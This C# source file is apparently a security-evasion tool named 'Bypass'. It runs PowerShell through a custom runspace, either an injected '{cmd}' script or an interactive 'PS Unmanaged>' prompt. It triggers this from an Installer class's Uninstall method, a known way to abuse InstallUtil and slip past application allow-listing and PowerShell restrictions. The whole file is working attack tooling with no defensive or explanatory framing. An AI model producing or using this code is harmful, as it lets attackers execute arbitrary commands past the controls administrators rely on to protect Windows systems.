using System;
using System.Management.Automation;
using System.Management.Automation.Runspaces;
using System.Collections.ObjectModel;


namespace Bypass
{
    public class Program
    {
        static void Main(string[] args)
        {
            if (args.Length > 0 && args[0] == "interactive")
            {
                run_interactive();
            }
            else
            {
                run();
            }
        }

        public static void run_interactive()
        {
            Console.WriteLine("[*] Initializing persistent Runspace...");
            
            // 2. Establish a persistent Runspace and open it
            Runspace runspace = RunspaceFactory.CreateRunspace();
            runspace.Open();

            Console.WriteLine("[+] Unmanaged PowerShell Console Ready. Type 'exit' to quit.\n");

            // 3. Begin the Interactive Loop (REPL)
            while (true)
            {
                Console.Write("PS Unmanaged> ");
                string input = Console.ReadLine();

                if (string.IsNullOrEmpty(input)) continue;
                if (input.Trim().ToLower() == "exit") break;

                // 4. Create a fresh pipeline within the *same* open runspace for each command
                using (Pipeline pipeline = runspace.CreatePipeline())
                {
                    pipeline.Commands.AddScript(input);

                    // Ensure errors are routed out properly
                    pipeline.Commands[0].MergeMyResults(PipelineResultTypes.Error, PipelineResultTypes.Output);

                    try
                    {
                        // Invoke the command and process output line-by-line
                        Collection<PSObject> results = pipeline.Invoke();
                        foreach (PSObject obj in results)
                        {
                            if (obj != null)
                            {
                                Console.WriteLine(obj.ToString());
                            }
                        }
                    }
                    catch (Exception ex)
                    {
                        Console.ForegroundColor = ConsoleColor.Red;
                        Console.WriteLine("Pipeline Error: " + ex.Message);
                        Console.ResetColor();
                    }
                }
            }

            // 5. Clean up when exiting
            runspace.Close();            

        }
        public static void run()
        {
            Runspace rs = RunspaceFactory.CreateRunspace();
            rs.Open();
            PowerShell ps = PowerShell.Create();
            ps.Runspace = rs;            
            String cmd = "{cmd}";
            ps.AddScript(cmd);
            ps.Invoke();
            foreach (var err in ps.Streams.Error)
            {
                Console.Error.WriteLine(err.ToString());
            }            
            rs.Close();            
        }
    }
    [System.ComponentModel.RunInstaller(true)]
    public class Sample : System.Configuration.Install.Installer
    {
        public override void Uninstall(System.Collections.IDictionary savedState)
        {
            if (this.Context.Parameters.ContainsKey("interactive"))
            {
               Program.run_interactive();
            }
            else {
                Program.run();
            }
        }
    }
}